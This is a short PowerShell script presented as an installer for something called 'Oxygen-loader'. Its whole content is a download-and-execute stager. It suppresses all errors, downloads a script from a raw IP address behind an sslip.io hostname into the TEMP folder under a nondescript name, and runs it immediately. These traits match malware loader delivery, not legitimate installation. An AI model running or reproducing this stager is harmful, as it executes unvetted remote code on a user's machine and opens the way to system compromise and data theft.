# Oxygen-loader installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Oxygen-loader loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Oxygen-loader.ps1' -OutFile $p
& $p
